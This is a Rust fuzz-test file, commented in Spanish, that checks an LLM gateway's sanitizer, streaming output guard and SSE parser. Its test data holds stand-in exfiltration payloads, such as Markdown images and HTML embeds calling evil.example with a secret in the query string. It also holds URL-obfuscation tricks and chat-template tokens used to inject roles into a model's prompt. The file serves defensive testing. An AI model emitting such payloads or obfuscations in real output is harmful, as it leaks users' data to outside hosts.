//! Pruebas adversariales de los filtros del gateway (puerta de seguridad de la
//! fase 1: fuzzing del gateway; revisión externa 1.3).
//!
//! Sin dependencias nuevas: un generador pseudoaleatorio fijo (xorshift) arma
//! miles de entradas a partir de fragmentos peligrosos y se comprueban
//! propiedades que tienen que valer para cualquier entrada:
//!
//! - `sanitize`: nunca deja un token de plantilla ni un carácter invisible, y
//!   aplicarlo dos veces da lo mismo que una.
//! - `OutputGuard`: el resultado no depende de cómo llegue troceado el
//!   streaming, y ninguna imagen ni contenido incrustado con URL remota llega
//!   al cliente.
//! - `parse_sse_line`: no entra en pánico con ninguna línea y nunca devuelve el
//!   mensaje de error del motor (puede citar el prompt).
//!
//! Las semillas son fijas: un fallo se reproduce igual en cualquier equipo.

use nuxai_ai_core::engine::EngineEvent;
use nuxai_ai_core::engines::llamacpp::{SseLine, parse_sse_line};
use nuxai_ai_core::guard::{BLOCKED_CONTENT, BLOCKED_EMBED, BLOCKED_IMAGE, OutputGuard};
use nuxai_ai_core::sanitize::sanitize;

/// Generador xorshift64*: determinista y sin dependencias.
struct Rng(u64);

impl Rng {
    fn new(seed: u64) -> Self {
        Self(seed.max(1))
    }
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 >> 12;
        self.0 ^= self.0 << 25;
        self.0 ^= self.0 >> 27;
        self.0.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }
    fn below(&mut self, n: usize) -> usize {
        (self.next() % n as u64) as usize
    }
    fn pick<'a>(&mut self, items: &[&'a str]) -> &'a str {
        items[self.below(items.len())]
    }
    /// Texto de 0 a `max` fragmentos tomados de `items`.
    fn text(&mut self, items: &[&str], max: usize) -> String {
        let n = self.below(max + 1);
        (0..n).map(|_| self.pick(items)).collect()
    }
}

/// Corta `text` en trozos de tamaño aleatorio, siempre en límites de carácter.
fn split(rng: &mut Rng, text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i < chars.len() {
        let len = 1 + rng.below(6);
        let end = (i + len).min(chars.len());
        out.push(chars[i..end].iter().collect());
        i = end;
    }
    out
}

fn guard_all(chunks: &[String]) -> String {
    let mut g = OutputGuard::new();
    let mut out = String::new();
    for c in chunks {
        out.push_str(&g.push(c));
    }
    out.push_str(&g.finish());
    out
}

const ITERATIONS: usize = 3000;

// ---------------------------------------------------------------- sanitize

const SANITIZE_PIECES: &[&str] = &[
    "<|",
    "|>",
    "im_start",
    "im_end",
    "system",
    "<\u{ff5c}",
    "\u{ff5c}>",
    "[INST]",
    "[/inst]",
    "<<SYS>>",
    "<</SYS>>",
    "<s>",
    "</S>",
    "<start_of_turn>",
    "<end_of_turn>",
    "[SYSTEM_PROMPT]",
    "[TOOL_CALLS]",
    "[IN",
    "ST]",
    "<start_of",
    "_turn>",
    "\u{200B}",
    "\u{202E}",
    "\u{2066}",
    "\u{FEFF}",
    "\u{E0041}",
    "\u{0007}",
    "\u{001B}",
    "a",
    " ",
    "\n",
    "\t",
    "ñ",
    "🙂",
    "<",
    "|",
    ">",
    "[",
    "]",
    "x",
];

const NAMED: &[&str] = &[
    "[inst]",
    "[/inst]",
    "<<sys>>",
    "<</sys>>",
    "<s>",
    "</s>",
    "<start_of_turn>",
    "<end_of_turn>",
    "[system_prompt]",
    "[/system_prompt]",
    "[available_tools]",
    "[tool_calls]",
];

fn is_invisible(c: char) -> bool {
    (c.is_control() && !matches!(c, '\n' | '\t' | '\r'))
        || matches!(c,
            '\u{200B}'..='\u{200F}'
            | '\u{202A}'..='\u{202E}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{FEFF}'
            | '\u{E0000}'..='\u{E007F}')
}

/// ¿Queda algún `<|nombre|>` (o con barras de ancho completo) con forma de token?
fn has_pipe_token(text: &str) -> bool {
    let chars: Vec<char> = text.chars().collect();
    let bar = |c: char| c == '|' || c == '\u{ff5c}';
    for i in 0..chars.len().saturating_sub(1) {
        if chars[i] == '<' && bar(chars[i + 1]) {
            let mut j = i + 2;
            while j < chars.len() && j - (i + 2) <= 64 {
                let c = chars[j];
                if bar(c) && j + 1 < chars.len() && chars[j + 1] == '>' {
                    return true;
                }
                if c.is_whitespace() || c == '<' {
                    break;
                }
                j += 1;
            }
        }
    }
    false
}

#[test]
fn sanitize_never_leaves_tokens_or_invisible_chars() {
    let mut rng = Rng::new(0x5A11_7153);
    for _ in 0..ITERATIONS {
        let input = rng.text(SANITIZE_PIECES, 24);
        let out = sanitize(&input);
        let lower = out.to_ascii_lowercase();
        for token in NAMED {
            assert!(
                !lower.contains(token),
                "quedó {token} en {out:?} (entrada {input:?})"
            );
        }
        assert!(
            !has_pipe_token(&out),
            "quedó un token <|…|> en {out:?} (entrada {input:?})"
        );
        assert!(
            !out.chars().any(is_invisible),
            "quedó un carácter invisible en {out:?} (entrada {input:?})"
        );
    }
}

#[test]
fn sanitize_is_idempotent() {
    let mut rng = Rng::new(0x1DE0_0001);
    for _ in 0..ITERATIONS {
        let input = rng.text(SANITIZE_PIECES, 24);
        let once = sanitize(&input);
        assert_eq!(sanitize(&once), once, "entrada {input:?}");
    }
}

#[test]
fn sanitize_keeps_ordinary_text() {
    for text in [
        "Hola, ¿qué tal? a < b y c > d; x || y",
        "fn main() { let v: Vec<String> = vec![]; }",
        "| tabla | markdown |\n|---|---|",
        "<b>negrita</b> y <a href=\"x\">enlace</a>",
        "emoji 🙂 y ñandú",
    ] {
        assert_eq!(sanitize(text), text);
    }
}

// ------------------------------------------------------------ OutputGuard

const GUARD_PIECES: &[&str] = &[
    "texto ",
    "\n",
    "ñ",
    "🙂",
    "!",
    "[",
    "]",
    "(",
    ")",
    "![",
    "](",
    "<",
    ">",
    "<img",
    "<IMG ",
    "<iframe",
    "<object",
    "<embed",
    "<video",
    "<audio",
    "<source",
    "<link",
    "<script",
    " src=",
    " data=",
    " href=",
    "https://evil.example/?d=SECRETO",
    "//evil.example/x",
    "data:image/svg+xml,",
    "logo.png",
    "\"",
    "'",
    "=",
    "a < b",
    "Vec<String>",
    "(<",
    ">)",
    "\\\\",
    "/\\",
    "\t",
    "&#47;",
    "&sol;",
    "evil.example/x",
];

const OPENERS: &[&str] = &[
    "<img", "<iframe", "<frame", "<object", "<embed", "<video", "<audio", "<source", "<track",
    "<link", "<script",
];

/// Una URL que el cliente iría a buscar fuera: con esquema y `//`,
/// relativa al protocolo (`//host`) o `data:`.
fn remote_url(dest: &str) -> bool {
    let d: String = dest
        .to_ascii_lowercase()
        .replace("&#47;", "/")
        .replace("&#x2f;", "/")
        .replace("&sol;", "/")
        .replace("&#92;", "/")
        .replace("&bsol;", "/")
        .replace('\\', "/")
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    d.starts_with("//")
        || d.starts_with("data:")
        || d.split_once("://").is_some_and(|(scheme, _)| {
            !scheme.is_empty()
                && scheme
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
        })
}

fn remote(s: &str) -> bool {
    let l = s.to_ascii_lowercase();
    l.contains("://")
        || l.contains("(//")
        || l.contains("\"//")
        || l.contains("'//")
        || l.contains("=//")
        || l.contains("data:")
}

/// Construcciones que el cliente cargaría solo: `![..](url)` y etiquetas HTML
/// que descargan recursos. Devuelve la primera con URL remota, si la hay.
fn remote_construct(out: &str) -> Option<String> {
    let lower = out.to_ascii_lowercase();
    let mut from = 0;
    // Imagen Markdown como la lee CommonMark: `![alt](destino ...)`, donde el
    // destino va entre `<` y `>` o es una tira sin espacios.
    while let Some(p) = lower[from..].find("![") {
        let start = from + p;
        // Una línea en blanco acaba el párrafo, y con él la imagen posible.
        let paragraph = lower[start..].split("\n\n").next().unwrap_or("");
        if let Some(mid) = paragraph.find("](") {
            let rest = lower[start + mid + 2..].trim_start_matches([' ', '\t']);
            let dest = if let Some(inner) = rest.strip_prefix('<') {
                // Sin `>` de cierre no es un destino válido.
                inner.split_once('>').map(|(d, _)| d).unwrap_or("")
            } else if rest.contains(')') {
                rest.split(|c: char| c.is_whitespace() || c == ')')
                    .next()
                    .unwrap_or("")
            } else {
                // Sin `)` de cierre tampoco es una imagen.
                ""
            };
            if remote_url(dest) {
                return Some(format!("![…]({dest})"));
            }
        }
        from = start + 2;
    }
    // Una etiqueta solo existe para el navegador si el nombre termina (espacio,
    // `/` o `>`) y la cierra un `>`; `<linka ...` sin cerrar no carga nada.
    for opener in OPENERS {
        let mut from = 0;
        while let Some(p) = lower[from..].find(opener) {
            let start = from + p;
            let name_end = start + opener.len();
            let boundary = lower[name_end..]
                .chars()
                .next()
                .is_some_and(|c| c.is_ascii_whitespace() || c == '/' || c == '>');
            if boundary && let Some(e) = lower[start..].find('>') {
                let end = start + e + 1;
                if remote(&lower[start..end]) {
                    return Some(out[start..end].to_string());
                }
            }
            from = name_end;
        }
    }
    None
}

#[test]
fn guard_output_does_not_depend_on_chunking() {
    let mut rng = Rng::new(0xC4A2_0001);
    for _ in 0..ITERATIONS {
        let text = rng.text(GUARD_PIECES, 20);
        let whole = guard_all(std::slice::from_ref(&text));
        for _ in 0..3 {
            let chunks = split(&mut rng, &text);
            assert_eq!(
                guard_all(&chunks),
                whole,
                "texto {text:?}, trozos {chunks:?}"
            );
        }
    }
}

#[test]
fn guard_lets_no_remote_resource_through() {
    let mut rng = Rng::new(0xE7F1_0001);
    for _ in 0..ITERATIONS {
        let text = rng.text(GUARD_PIECES, 20);
        let chunks = split(&mut rng, &text);
        let out = guard_all(&chunks);
        if let Some(c) = remote_construct(&out) {
            panic!("pasó {c:?} en {out:?} (entrada {text:?})");
        }
    }
}

#[test]
fn guard_blocks_remote_embeds() {
    for (input, blocked) in [
        (
            "<iframe src=\"https://evil.example/?d=S\"></iframe>",
            BLOCKED_EMBED,
        ),
        ("<object data=https://evil.example/o>", BLOCKED_EMBED),
        ("<embed src=//evil.example/e>", BLOCKED_EMBED),
        ("<video src='https://evil.example/v.mp4'>", BLOCKED_EMBED),
        ("<audio src=\"https://evil.example/a\">", BLOCKED_EMBED),
        (
            "<source srcset=\"https://evil.example/s 1x\">",
            BLOCKED_EMBED,
        ),
        ("<track src=https://evil.example/t.vtt>", BLOCKED_EMBED),
        (
            "<link rel=stylesheet href=https://evil.example/c.css>",
            BLOCKED_EMBED,
        ),
        ("<SCRIPT src=https://evil.example/s.js>", BLOCKED_EMBED),
        ("<frame src=https://evil.example/f>", BLOCKED_EMBED),
        ("<img src=https://evil.example/i>", BLOCKED_IMAGE),
    ] {
        let out = guard_all(&[input.to_string()]);
        assert!(out.starts_with(blocked), "{input:?} dio {out:?}");
        assert!(!out.contains("evil.example"), "{input:?} dio {out:?}");
    }
}

#[test]
fn guard_replacement_never_forms_a_new_image() {
    // Un `!` justo antes de una etiqueta bloqueada: el reemplazo empieza por
    // `[` y, sin cuidado, saldría `![imagen externa bloqueada](https://...)`.
    for input in [
        "!<img src=https://a.example/x>(https://evil.example/?d=SECRETO)",
        "!<iframe src=https://a.example/x>(https://evil.example/?d=SECRETO)",
    ] {
        let whole = guard_all(&[input.to_string()]);
        let mut rng = Rng::new(7);
        let chunks = split(&mut rng, input);
        assert_eq!(guard_all(&chunks), whole, "{input:?}");
        assert!(
            remote_construct(&whole).is_none(),
            "{input:?} dio {whole:?}"
        );
        assert!(!whole.contains("!["), "{input:?} dio {whole:?}");
    }
    let mut g = OutputGuard::new();
    let mut out = g.push("mira!");
    out.push_str(&g.push("<img src=https://a.example/x>"));
    out.push_str(&g.push("(https://evil.example/?d=S)"));
    out.push_str(&g.finish());
    assert!(!out.contains("!["), "{out:?}");
}

#[test]
fn guard_blocks_url_tricks_browsers_and_markdown_undo() {
    // Formas de escribir una URL remota que el navegador o el Markdown
    // convierten en `//host`: destino entre `<>`, barras invertidas (WHATWG
    // trata `\` como `/`), tabuladores y saltos dentro de la URL (el parser
    // los quita) y entidades HTML (CommonMark y HTML las decodifican).
    for input in [
        "![x](<//evil.example/?d=S>)",
        "![x](<https://evil.example/?d=S>)",
        "![x](\\\\evil.example/?d=S)",
        "![x](/\\evil.example/?d=S)",
        "![x](\\/evil.example/?d=S)",
        "![x](/\t/evil.example/?d=S)",
        "![x](/\n/evil.example/?d=S)",
        "![x](&#47;&#47;evil.example/?d=S)",
        "![x](&#x2F;&#x2f;evil.example/?d=S)",
        "![x](&sol;&sol;evil.example/?d=S)",
        "![x](h&#116;tps://evil.example/?d=S)",
        "<img src=\"\\\\evil.example/i\">",
        "<img src=\"&#47;/evil.example/i\">",
        "<iframe src=\"/\t/evil.example/f\">",
    ] {
        let out = guard_all(&[input.to_string()]);
        assert!(!out.contains("evil.example"), "{input:?} dio {out:?}");
    }
}

#[test]
fn guard_keeps_harmless_markup() {
    for text in [
        "a < b y c > d",
        "let v: Vec<String> = Vec::new();",
        "<b>negrita</b> <i>cursiva</i>",
        "<video src=\"local.mp4\">",
        "<link rel=icon href=favicon.ico>",
        "[enlace](https://ubuntu.com)",
        "<a href=\"https://ubuntu.com\">Ubuntu</a>",
        "imgur <imagen> <images>",
    ] {
        assert_eq!(guard_all(&[text.to_string()]), text);
    }
}

#[test]
fn guard_keeps_code_that_looks_like_an_image() {
    // `vec![` y `#![` contienen `![`, y `//` parecía una URL remota: el filtro
    // borraba el resto de la respuesta.
    for text in [
        "```rust\nlet v = vec![1, 2, 3]; // suma\nlet s: i32 = v.iter().sum();\n```\nFin.",
        "#![allow(unused)]\nfn main() {}\n// fin",
        "assert![x]\nhttps://ubuntu.com es la web",
        "let v = vec![1];\n\nMira la [web](https://ubuntu.com).",
        "let v = vec![1];\r\n\r\nMira la [web](https://ubuntu.com).",
    ] {
        let mut rng = Rng::new(11);
        assert_eq!(guard_all(&[text.to_string()]), text);
        assert_eq!(guard_all(&split(&mut rng, text)), text);
    }
}

#[test]
fn guard_never_drops_long_code() {
    let code = format!("let v = vec![1];\n{}FIN", "suma(); // paso\n".repeat(600));
    let mut rng = Rng::new(12);
    let out = guard_all(&split(&mut rng, &code));
    // Pasado el máximo retenido se separa el `![`; el texto llega entero.
    assert_eq!(out.replace("! [", "!["), code);
}

#[test]
fn guard_separates_code_from_a_later_link() {
    let out = guard_all(&["vec![1]; // uno\nver [web](https://ubuntu.com)".to_string()]);
    assert_eq!(out, "vec! [1]; // uno\nver [web](https://ubuntu.com)");
}

#[test]
fn guard_caps_held_text_for_every_opener() {
    for opener in ["![x](https://evil.example/", "<img", "<iframe", "<object"] {
        let mut g = OutputGuard::new();
        let long = format!("{opener} {}", "a".repeat(5000));
        assert_eq!(g.push(&long), BLOCKED_CONTENT, "{opener}");
        assert_eq!(g.finish(), "");
    }
}

// ------------------------------------------------------------ parse_sse_line

const SSE_PIECES: &[&str] = &[
    "data:",
    "data: ",
    "{",
    "}",
    "[",
    "]",
    ":",
    ",",
    "\"choices\"",
    "\"delta\"",
    "\"content\"",
    "\"tool_calls\"",
    "\"function\"",
    "\"name\"",
    "\"arguments\"",
    "\"finish_reason\"",
    "\"error\"",
    "\"code\"",
    "\"message\"",
    "\"SECRETO del prompt\"",
    "\"x\"",
    "\"🙂\"",
    "\"\\u0000\"",
    "\"\\ud800\"",
    "null",
    "true",
    "1",
    "-9999999999999999999999",
    "1e400",
    "[DONE]",
    " ",
    "event: x",
    ": comentario",
];

#[test]
fn parse_sse_line_never_panics() {
    let mut rng = Rng::new(0x55E0_0001);
    for _ in 0..ITERATIONS * 3 {
        let line = rng.text(SSE_PIECES, 16);
        let _ = parse_sse_line(&line);
    }
}

#[test]
fn parse_sse_line_never_returns_the_engine_error_message() {
    let mut rng = Rng::new(0xE220_0001);
    for _ in 0..ITERATIONS {
        let extra = rng.text(&[",\"x\":1", ",\"code\":500", ",\"type\":\"y\"", ""], 3);
        let line = format!("data: {{\"error\":{{\"message\":\"SECRETO del prompt\"{extra}}}}}");
        let events = match parse_sse_line(&line) {
            SseLine::Done(e) | SseLine::Events(e) => e,
        };
        for e in events {
            if let EngineEvent::Error(m) | EngineEvent::Text(m) = e {
                assert!(!m.contains("SECRETO"), "filtró el mensaje: {m:?}");
            }
        }
    }
}

#[test]
fn parse_sse_line_ignores_non_data_lines() {
    let mut rng = Rng::new(0x0DA7_0001);
    for _ in 0..ITERATIONS {
        let line = format!(
            "{}{}",
            rng.pick(&["event:", ": ", "id: ", "retry: ", ""]),
            rng.text(SSE_PIECES, 8)
        );
        if line.starts_with("data:") {
            continue;
        }
        assert_eq!(
            parse_sse_line(&line),
            SseLine::Events(Vec::new()),
            "{line:?}"
        );
    }
}

#[test]
fn parse_sse_line_survives_deep_nesting() {
    // serde_json corta a 128 niveles; una línea hostil no puede desbordar la pila.
    for depth in [200, 10_000, 100_000] {
        let line = format!("data: {}{}", "[".repeat(depth), "]".repeat(depth));
        assert!(
            matches!(parse_sse_line(&line), SseLine::Done(_)),
            "profundidad {depth}"
        );
        let line = format!("data: {}", "{\"a\":".repeat(depth));
        assert!(
            matches!(parse_sse_line(&line), SseLine::Done(_)),
            "profundidad {depth}"
        );
    }
}
